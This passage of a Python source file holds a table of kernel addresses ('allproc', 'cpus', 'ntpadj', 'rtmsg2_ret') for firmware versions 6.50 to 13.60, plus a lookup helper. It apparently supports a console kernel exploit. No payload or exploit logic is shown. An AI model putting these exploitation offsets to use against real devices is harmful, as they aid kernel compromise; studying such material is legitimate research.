    '6.50':  {'rtmsg2_ret': 0xa9eef0, 'cpus': 0x277e4c0, 'ntpadj': 0x1a7f478, 'allproc': 0x34c9d20},
    '7.00':  {'rtmsg2_ret': 0xa83731, 'cpus': 0x27706c0, 'ntpadj': 0x1a6fe18, 'allproc': 0x34a9d50},
    '7.01':  {'rtmsg2_ret': 0xa83731, 'cpus': 0x27706c0, 'ntpadj': 0x1a6fe18, 'allproc': 0x34a9d50},
    '7.20':  {'rtmsg2_ret': 0xa83b81, 'cpus': 0x2770780, 'ntpadj': 0x1a6fed8, 'allproc': 0x34a9d50},
    '7.40':  {'rtmsg2_ret': 0xa83b81, 'cpus': 0x2770780, 'ntpadj': 0x1a6fed8, 'allproc': 0x34a9d50},
    '7.60':  {'rtmsg2_ret': 0xa84191, 'cpus': 0x2770800, 'ntpadj': 0x1a6fed8, 'allproc': 0x34a9d50},
    '7.61':  {'rtmsg2_ret': 0xa84191, 'cpus': 0x2770800, 'ntpadj': 0x1a6fed8, 'allproc': 0x34a9d50},
    '8.00':  {'rtmsg2_ret': 0xa9cac5, 'cpus': 0x27914e0, 'ntpadj': 0x1a8ff48, 'allproc': 0x34e5d50},
    '8.20':  {'rtmsg2_ret': 0xa9dec5, 'cpus': 0x27913a0, 'ntpadj': 0x1a8ff48, 'allproc': 0x34e5d50},
    '8.40':  {'rtmsg2_ret': 0xa9e155, 'cpus': 0x27913a0, 'ntpadj': 0x1a8ff48, 'allproc': 0x34e5d50},
    '8.60':  {'rtmsg2_ret': 0xa9e3d5, 'cpus': 0x27913a0, 'ntpadj': 0x1a8ff48, 'allproc': 0x34e5d50},
    '9.00':  {'rtmsg2_ret': 0xac1451, 'cpus': 0x2787ab0, 'ntpadj': 0x1a588e8, 'allproc': 0x33f5d50},
    '9.20':  {'rtmsg2_ret': 0xac1471, 'cpus': 0x2787ab0, 'ntpadj': 0x1a588e8, 'allproc': 0x33f5d50},
    '9.40':  {'rtmsg2_ret': 0xac19e1, 'cpus': 0x2787ab0, 'ntpadj': 0x1a588e8, 'allproc': 0x33f5d50},
    '9.60':  {'rtmsg2_ret': 0xac1bc1, 'cpus': 0x2787ab0, 'ntpadj': 0x1a588e8, 'allproc': 0x33f5d50},
    '10.00': {'rtmsg2_ret': 0xadf87f, 'cpus': 0x27a8130, 'ntpadj': 0x1a78978, 'allproc': 0x3425d70},
    '10.01': {'rtmsg2_ret': 0xadf87f, 'cpus': 0x27a8130, 'ntpadj': 0x1a78978, 'allproc': 0x3425d70},
    '10.20': {'rtmsg2_ret': 0xadfa9f, 'cpus': 0x27a8130, 'ntpadj': 0x1a78978, 'allproc': 0x3425d70},
    '10.40': {'rtmsg2_ret': 0xadfa9f, 'cpus': 0x27a8130, 'ntpadj': 0x1a78978, 'allproc': 0x3425d70},
    '10.60': {'rtmsg2_ret': 0xadfa7f, 'cpus': 0x27a8130, 'ntpadj': 0x1a78978, 'allproc': 0x3425d70},
    '11.00': {'rtmsg2_ret': 0xb52b61, 'cpus': 0x2929e50, 'ntpadj': 0x1af9f18, 'allproc': 0x35a5d70},
    '11.20': {'rtmsg2_ret': 0xb52b61, 'cpus': 0x2929e50, 'ntpadj': 0x1af9f18, 'allproc': 0x35a5d70},
    '11.40': {'rtmsg2_ret': 0xb53751, 'cpus': 0x2929e90, 'ntpadj': 0x1af9f38, 'allproc': 0x35a5d70},
    '11.60': {'rtmsg2_ret': 0xb53301, 'cpus': 0x2929ed0, 'ntpadj': 0x1af9f38, 'allproc': 0x35a5d70},
    '12.00': {'rtmsg2_ret': 0xb6ec71, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '12.02': {'rtmsg2_ret': 0xb6ec71, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '12.20': {'rtmsg2_ret': 0xb6eaf1, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '12.40': {'rtmsg2_ret': 0xb6eaf1, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '12.60': {'rtmsg2_ret': 0xb6eb51, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '12.70': {'rtmsg2_ret': 0xb6eb51, 'cpus': 0x294b400, 'ntpadj': 0x1b1ab78, 'allproc': 0x35d5e00},
    '13.00': {'rtmsg2_ret': 0xad8582, 'cpus': 0x28bec80, 'ntpadj': 0x1a8ba78, 'allproc': 0x3575e00},
    '13.20': {'rtmsg2_ret': 0xad8790, 'cpus': 0x28bec80, 'ntpadj': 0x1a8ba78, 'allproc': 0x3575e00},
    '13.40': {'rtmsg2_ret': 0xad8aa0, 'cpus': 0x28bee80, 'ntpadj': 0x1a8bab8, 'allproc': 0x3579e80},
    '13.42': {'rtmsg2_ret': 0xad8aa0, 'cpus': 0x28bee80, 'ntpadj': 0x1a8bab8, 'allproc': 0x3579e80},
    '13.60': {'rtmsg2_ret': 0xae2da0, 'cpus': 0x28cef60, 'ntpadj': 0x1a9bab8, 'allproc': 0x3589e80},
}


def get_fw(table, version):
    """Look up firmware version in an offset table, or fail with available versions."""
    if version in table:
        return table[version]
    available = ', '.join(sorted(table.keys(), key=lambda v: [int(x) for x in v.split('.')]))
    raise ValueError(f'No offsets for firmware {version}. Available: {available}')
